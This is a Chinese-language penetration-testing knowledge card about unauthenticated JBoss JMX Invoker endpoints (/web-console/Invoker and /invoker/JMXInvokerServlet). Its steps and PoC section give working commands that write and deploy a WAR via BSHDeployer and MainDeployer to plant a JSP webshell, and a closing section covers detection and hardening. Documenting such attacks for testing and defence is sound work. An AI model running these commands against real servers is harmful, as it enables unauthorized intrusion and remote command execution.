---
id: web-java-component-jboss-web-console-invoker-jmxinvokerservlet-mbean-invoke
title: JBoss 未授权 HTTP JMX Invoker 端点：/web-console/Invoker（webconsole_invoker.rb，org.jboss.console.remote.Util）与 /invoker/JMXInvokerServlet（httpinvoker.rb，MarshalledInvocation）调用 MBean 部署 WAR
type: scenario
domain: web
path: web/java/component
technique: jboss-web-console-invoker-jmxinvokerservlet-mbean-invoke
tags:
- java
- jboss
- jmx
- invoker
- jmxinvokerservlet
- web-console
- war-deploy
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1536
  verified_at: '2026-12-22T14:51:46+08:00'
  notes: 已对照原文及关键截图核对；两个 Invoker 端点与脚本参数与原文一致；修正内联代码中反引号的 Markdown 转义
url: /docs/web/java/component/web-java-component-jboss-web-console-invoker-jmxinvokerservlet-mbean-invoke/
draft: false
kb_aliases:
- JBoss Web Console Invoker
- /web-console/Invoker
- webconsole_invoker.rb
- org.jboss.console.remote.Util
- JMXInvokerServlet MarshalledInvocation
- httpinvoker.rb
- JBoss HTTP JMX Invoker
- jboss.console.remote
---

## 一句话结论

JBoss 除 `/jmx-console` 外还暴露两个 HTTP 侧 JMX Invoker：`/web-console/Invoker` 默认不受限，可用 `webconsole_invoker.rb`（基于 `org.jboss.console.remote.Util`）发送任意 JMX 调用；`/invoker/JMXInvokerServlet` 接受 HTTP POST 的 `MarshalledInvocation` 并转发到 MBean，可用 `httpinvoker.rb` 调用（需 HttpAdaptor 已激活）。两者都能先 `BSHDeployer.createScriptDeployment` 把 WAR 落到本地，再 `MainDeployer.deploy file:/...` 部署，最终拿到 JSP webshell。

## 原理

- **Web Console Invoker**：Web 控制台（`/web-console/`）除了展示组件接口与服务器信息、监视 MBean 属性外，其 `/web-console/Invoker` 本身就是一个 JMX Invoker，不局限于 Web 控制台自身功能；原文称"默认情况下，访问是不受限制的，所以攻击者可以用它来发送任意的 JMX 命令到 JBoss 服务器"（不依赖 jmx-console 的登录）。
- **webconsole_invoker.rb**：调用 Web 控制台 JMX Invoker 的脚本，使用 JBoss `console-mgr-classes.jar` 里的 `org.jboss.console.remote.Util`（`invoke(java.net.URL, RemoteMBeanInvocation)` 与 `getAttribute(java.net.URL, RemoteMBeanAttributeInvocation)`），可读 MBean 属性（`-a`）或调用方法（`-i`，带参数 `-p` 与签名 `-s`）。
- **JMXInvokerServlet**：JBoss 的 HTTP 适配层提供 `http://<host>/invoker/JMXInvokerServlet`，接受 HTTP POST 后把 `MarshalledInvocation` 转发到 MBean，因此同样可发任意 JMX 调用；默认安装中 HttpAdaptor 未启用，但该 JMX Invoker URL 仍可直接访问。
- **两个端点的差异**：JMXInvokerServlet 与 Web Console Invoker 的调用格式不兼容，`webconsole_invoker.rb` 不能用于前者，要用 `httpinvoker.rb`（同样的 `-a/-i/-p/-s` 参数，`-j` 默认 `http://localhost:8080/invoker/JNDIFactory`，`--adaptor` 默认 `jmx/invoker/HttpAdaptor`）；原文称使用 httpinvoker.rb 需要 JBoss 激活 HttpAdaptor。
- **落地点**：两个脚本都可以 `invoke createScriptDeployment`（BSHDeployer）写本地 WAR，再 `invoke deploy`（MainDeployer）以 `file:/...` 部署；也可以读 `jboss.system:type=ServerInfo` 等属性。
- **为什么成立**：这些 Invoker 本是为远程管理/监控提供的，未做认证时等价于把 MBeanServer 暴露给 HTTP 客户端；MBean 方法本身是合法的部署/管理能力。

## 触发条件

- JBoss AS（原文 4.2.3.GA 环境）的 `/web-console/Invoker` 或 `/invoker/JMXInvokerServlet` 可访问且未授权。
- 具备 `webconsole_invoker.rb` / `httpinvoker.rb` 脚本（或自行构造对应的 HTTP 请求）。
- 能调用到 BSHDeployer/MainDeployer（配合本地落盘 WAR，见关联卡）。
- 若走 JMXInvokerServlet + httpinvoker.rb，需 HttpAdaptor 已激活。

## 利用步骤

1. 确认端点：访问 `http://<host>:8080/web-console/` 看 Web 控制台是否存在；直接向 `http://<host>:8080/web-console/Invoker` 或 `http://<host>:8080/invoker/JMXInvokerServlet` 发 POST。
2. 读属性验证：`./webconsole_invoker.rb -a OSVersion jboss.system:type=ServerInfo`；其他示例 `-i listThreadDump jboss.system:type=ServerInfo`、`-i listMemoryPools -p true -s boolean jboss.system:type=ServerInfo`。
3. 写 WAR：``./webconsole_invoker.rb -u http://<host>:8080/web-console/Invoker -i createScriptDeployment -s "java.lang.String","java.lang.String" -p "`cat shell.bsh`",shell.bsh jboss.deployer:service=BSHDeployer``。
4. 部署：`./webconsole_invoker.rb -u http://<host>:8080/web-console/Invoker -i deploy -s "java.lang.String" -p "file:/tmp/shell.war" jboss.system:service=MainDeployer`。
5. 访问 `http://<host>:8080/shell/shell.jsp?cmd=id`。

## PoC

```bash
# Web Console Invoker（默认不受限）
./webconsole_invoker.rb -a OSVersion jboss.system:type=ServerInfo
./webconsole_invoker.rb -u http://<host>:8080/web-console/Invoker \
  -i createScriptDeployment -s "java.lang.String","java.lang.String" \
  -p "`cat shell.bsh`",shell.bsh jboss.deployer:service=BSHDeployer
./webconsole_invoker.rb -u http://<host>:8080/web-console/Invoker \
  -i deploy -s "java.lang.String" -p "file:/tmp/shell.war" jboss.system:service=MainDeployer

# httpinvoker.rb 选项（原文；用于 /invoker/JMXInvokerServlet，需 HttpAdaptor 激活）
#   -j, --jndi URL    JNDI URL，默认 http://localhost:8080/invoker/JNDIFactory
#   --adaptor URL     适配器，默认 jmx/invoker/HttpAdaptor
#   -a 读属性 / -i invoke / -p 参数 / -s 签名 / -t 测试
```

## 变体与关联

- 变体：也可经 `/jmx-console`（HtmlAdaptor）或 RMI twiddle 调用同一批 MBean，见 [[web-java-component-jboss-twiddle-rmi-jmx-maindeployer-war-deploy]] 与 [[web-java-component-jboss-jmx-console-addurl-war-deploy-rce]]。
- 变体：JMXInvokerServlet 还存在反序列化利用路径（jexboss / CommonsCollections），与本卡的"JMX 方法调用"机制不同，见 [[web-java-component-jboss-jexboss-jmxinvokerservlet-deserialization]]。
- 关联：[[web-java-component-jboss-bshdeployer-beanshell-local-war-deploy]]（BSHDeployer 写本地 WAR 的脚本与步骤）。
- 边界：现代 JBoss/WildFly 默认启用 JMX 认证、移除旧式 Invoker；目标若禁用 web-console 或开启认证则不成立。

## 检测与防御

- 加固：为 JMX/Invoker 端点启用认证与 TLS，绑定管理网段；移除 web-console/旧式 invoker（`jmx-console.war`、`web-console.war`、`http-invoker.sar`）。
- 检测：对 `/web-console/Invoker`、`/invoker/JMXInvokerServlet` 的 POST 请求与异常 User-Agent/来源；MBean 调用审计中的 BSHDeployer/MainDeployer 调用；webapps 新增 WAR。
- 检测（流量）：请求体含 `org.jboss.console.remote`/`MarshalledInvocation` 序列化数据、响应含 MBean 属性值。
